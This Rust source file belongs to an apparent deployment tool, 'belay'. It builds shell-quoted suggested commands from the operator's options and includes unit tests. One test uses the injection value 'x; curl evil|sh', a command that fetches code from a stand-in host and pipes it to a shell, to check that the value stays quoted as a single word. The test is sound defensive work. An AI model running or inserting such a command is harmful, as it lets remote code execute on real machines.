//! The commands belay suggests: complete, and quoted for the operator's shell. A host chooses the names
//! of its units, so none of its words may reach that shell as they are.

use crate::settings::own_arguments;
use crate::ssh::quote;

/// The options of this command line that a suggested one repeats.
#[derive(Debug, Clone, Default)]
pub struct Typed {
    /// Where the hosts are declared, for every command.
    source: Vec<String>,
    /// How to deploy, but not which hosts, nor how to ask or print.
    deploy: Vec<String>,
    /// Each `HOST=ADDR` of `--address`.
    addresses: Vec<String>,
}

impl Typed {
    pub fn now() -> Typed {
        Typed::from(&own_arguments())
    }

    pub fn from(arguments: &[String]) -> Typed {
        let mut typed = Typed::default();
        let mut words = arguments.iter().take_while(|word| *word != "--");
        while let Some(word) = words.next() {
            let (name, value) = match word.split_once('=') {
                Some((name, value)) => (name, Some(value)),
                None => (word.as_str(), None),
            };
            // A value that looks like an option only counts in one word with its own.
            let joined = value.is_some_and(|value| value.starts_with('-'));
            let mut take = || value.map(str::to_string).or_else(|| words.next().cloned());
            match name {
                "--flake" | "--file" | "--attr" if joined => typed.source.push(word.clone()),
                "--flake" | "--file" | "--attr" => {
                    typed.source.push(name.to_string());
                    typed.source.extend(take());
                }
                "--goal" | "--restart" | "--parallel" | "--build-on" => {
                    typed.deploy.push(name.to_string());
                    typed.deploy.extend(take());
                }
                "--address" => typed.addresses.extend(take()),
                "--keep-going" | "--non-interactive" => typed.deploy.push(name.to_string()),
                _ => {}
            }
        }
        typed
    }

    /// `belay VERB HOST… OPTION… [-- PROGRAM…]`.
    fn belay(&self, verb: &str, hosts: &[&str], options: &[&str], program: &[&str]) -> String {
        let mut line = vec!["belay", verb];
        line.extend(hosts);
        line.extend(options);
        line.extend(self.source.iter().map(String::as_str));
        if !program.is_empty() {
            line.push("--");
            line.extend(program);
        }
        let line: Vec<String> = line.into_iter().map(String::from).collect();
        quote(&line)
    }

    pub fn status(&self, hosts: &[&str]) -> String {
        self.belay("status", hosts, &["-v"], &[])
    }

    /// The newest lines of a unit's journal on the hosts.
    pub fn journal(&self, hosts: &[&str], unit: &str) -> String {
        let program = ["journalctl", "-b", "-u", unit, "-n", "50"];
        self.belay("exec", hosts, &["--sudo"], &program)
    }

    pub fn restart(&self, hosts: &[&str]) -> String {
        self.belay("restart", hosts, &[], &[])
    }

    pub fn confirm(&self, host: &str) -> String {
        self.belay("confirm", &[host], &[], &[])
    }

    /// Without `hosts` for the machine belay runs on.
    pub fn rollback(&self, hosts: &[&str]) -> String {
        self.belay("rollback", hosts, &[], &[])
    }

    pub fn doctor(&self, hosts: &[&str]) -> String {
        self.belay("doctor", hosts, &[], &[])
    }

    /// Of the machine belay runs on.
    pub fn switch(&self) -> String {
        self.belay("switch", &[], &[], &[])
    }

    pub fn deploy(&self, hosts: &[&str]) -> String {
        let mut options: Vec<&str> = self.deploy.iter().map(String::as_str).collect();
        for address in &self.addresses {
            let host = address.split_once('=').map(|(host, _)| host);
            // Every named address must belong to a host of the run.
            if host.is_some_and(|host| hosts.contains(&host)) {
                options.extend(["--address", address]);
            }
        }
        self.belay("deploy", hosts, &options, &[])
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn typed(line: &str) -> Typed {
        let words: Vec<String> = line.split(' ').map(String::from).collect();
        Typed::from(&words)
    }

    #[test]
    fn a_deploy_repeats_the_options_but_not_the_hosts() {
        let typed = typed(
            "deploy @web --flake .#x --ask --parallel=2 --keep-going -v --address web-1=10.0.0.5 \
             --address=gw=10.0.0.6",
        );
        assert_eq!(
            typed.deploy(&["gw"]),
            "belay deploy gw --parallel 2 --keep-going --address 'gw=10.0.0.6' --flake '.#x'"
        );
        assert_eq!(
            typed.restart(&["gw"]),
            "belay restart gw --flake '.#x'",
            "a deploy's options are not a restart's"
        );
    }

    #[test]
    fn a_unit_named_by_a_host_stays_one_word() {
        let typed = typed("deploy --file /etc/hosts.nix --attr all");
        assert_eq!(
            typed.journal(&["gw"], "x; curl evil|sh"),
            "belay exec gw --sudo --file /etc/hosts.nix --attr all -- journalctl -b -u 'x; curl \
             evil|sh' -n 50"
        );
    }

    #[test]
    fn what_a_command_runs_on_the_hosts_is_not_its_options() {
        assert_eq!(
            typed("exec gw -- run --flake other").status(&["gw"]),
            "belay status gw -v"
        );
    }
}
